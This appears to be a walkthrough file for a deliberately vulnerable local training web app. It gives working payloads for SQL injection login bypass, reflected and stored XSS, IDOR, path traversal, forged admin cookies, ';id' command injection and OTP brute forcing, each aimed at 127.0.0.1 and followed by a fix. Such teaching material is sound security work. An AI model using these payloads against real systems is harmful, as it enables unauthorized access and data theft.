# vuln-lab — writeups

Each challenge has one flag and one lesson. **Try each one before reading the solution.**

---

## 1. SQL Injection — login bypass

**Where:** `POST /login`

The handler builds the query with `format!`:

```rust
let sql = format!(
    "SELECT username, role FROM users WHERE username = '{}' AND password = '{}'",
    username, password
);
```

**Payload** (username field):

```
' OR role='admin' --
```

```bash
curl -s -X POST http://127.0.0.1:8080/login \
  --data-urlencode "username=' OR role='admin' -- " \
  --data "password=x"
```

The query becomes:

```sql
SELECT username, role FROM users WHERE username = '' OR role='admin' -- ' AND password = 'x'
```

`--` comments out the password check, and the first row is the admin. The session cookie
is then `session=admin`, so `/dashboard` also shows the flag.

**Fix:** use prepared statements — `conn.query_row("... WHERE username = ?1 AND password = ?2", params![...])` — and store password hashes (argon2/bcrypt), not plaintext.

---

## 2. Reflected XSS

**Where:** `GET /search?q=`

The page echoes the parameter unescaped:

```rust
html.push_str(&format!("<p>You searched for: {q}</p>"));
```

**Payload:**

```
/search?q=<script>alert(1)</script>
```

```bash
curl -s "http://127.0.0.1:8080/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
```

**Fix:** escape all output (`html_escape`) or use a template engine with auto-escaping, plus a strict CSP.

---

## 3. Stored XSS

**Where:** `GET /guestbook` (after `POST /guestbook`)

Messages are saved to SQLite and rendered raw inside `<li>`:

```rust
html.push_str(&format!("<li><b>{name}</b>: {message}</li>"));
```

**Payload:**

```bash
curl -s -X POST http://127.0.0.1:8080/guestbook \
  --data-urlencode "name=attacker" \
  --data-urlencode "message=<script>alert(1)</script>"
```

Any visitor to `/guestbook` gets the script executed (stored XSS). In a real app an admin
bot visiting the page would be the victim; in this lab the server shows the flag when a
stored message contains a script tag.

**Fix:** escape on output (not on input), validate/sanitize HTML with an allow-list library.

---

## 4. IDOR — insecure direct object reference

**Where:** `GET /invoice?id=1`

Invoices are fetched only by id; there is no ownership check:

```sql
SELECT id, owner, item, amount, note FROM invoices WHERE id = ?1
```

**Payload:**

```bash
curl -s "http://127.0.0.1:8080/invoice?id=3"
```

Invoice #3 belongs to `admin` and its `note` contains the flag.

**Fix:** check that the invoice owner matches the logged-in session user before returning it.

---

## 5. Path Traversal

**Where:** `GET /files?name=report.txt`

The file name is appended to `labdata/public/` with no sanitisation:

```rust
let target = PathBuf::from("labdata/public").join(&name);
```

**Payload:**

```bash
curl -s "http://127.0.0.1:8080/files?name=../flag.txt"
```

`labdata/public/../flag.txt` resolves to `labdata/flag.txt`. The app still refuses paths
outside `labdata/` (canonicalise + `starts_with`), so `../../../../etc/passwd` returns 403.

**Fix:** allow-list file names, or canonicalise the final path and verify it starts with the
intended root directory (what this lab does as a safety net).

---

## 6. Broken Access Control — cookie trust

**Where:** `GET /admin`

The gate reads the client-supplied `role` cookie:

```rust
let role = cookie_value(&req, "role").unwrap_or_default();
if role == "admin" { ... }
```

**Payload:**

```bash
curl -s -H "Cookie: role=admin" http://127.0.0.1:8080/admin
```

**Fix:** authorisation must be decided server-side from a signed session (or the database),
never from a plain cookie the client can edit.

---

## 7. Command Injection (simulated)

**Where:** `GET /ping?host=127.0.0.1`

The lab simulates a ping wrapper built with string concatenation
(`sh -c "ping -c 1 " + host`). Any of `;`, `&`, `|`, `` ` `` or `$(` in the parameter
triggers the simulated shell output and the flag. **No shell is actually executed.**

**Payload:**

```bash
curl -s "http://127.0.0.1:8080/ping?host=127.0.0.1;id"
```

**Fix:** never build shell commands from strings — spawn the binary directly with an
argument array (`Command::new("ping").arg("-c").arg("1").arg(host)`) and validate the host.

---

## 8. No Rate Limit — OTP brute force

**Where:** `POST /otp`

The secret is a 3-digit code (1000 possibilities) and there is no lockout, delay or
attempt counter. A script finds it in at most 1000 requests:

```python
import urllib.request, urllib.parse

for i in range(1000):
    data = urllib.parse.urlencode({"code": f"{i:03d}"}).encode()
    req = urllib.request.Request("http://127.0.0.1:8080/otp", data=data, method="POST")
    try:
        body = urllib.request.urlopen(req).read().decode()
        if "FLAG{" in body:
            print("code:", f"{i:03d}", body)
            break
    except urllib.error.HTTPError:
        pass
```

**Fix:** rate-limit per account/IP, lock after N failed attempts, use a 6-digit code with a
short TTL, and log failures.
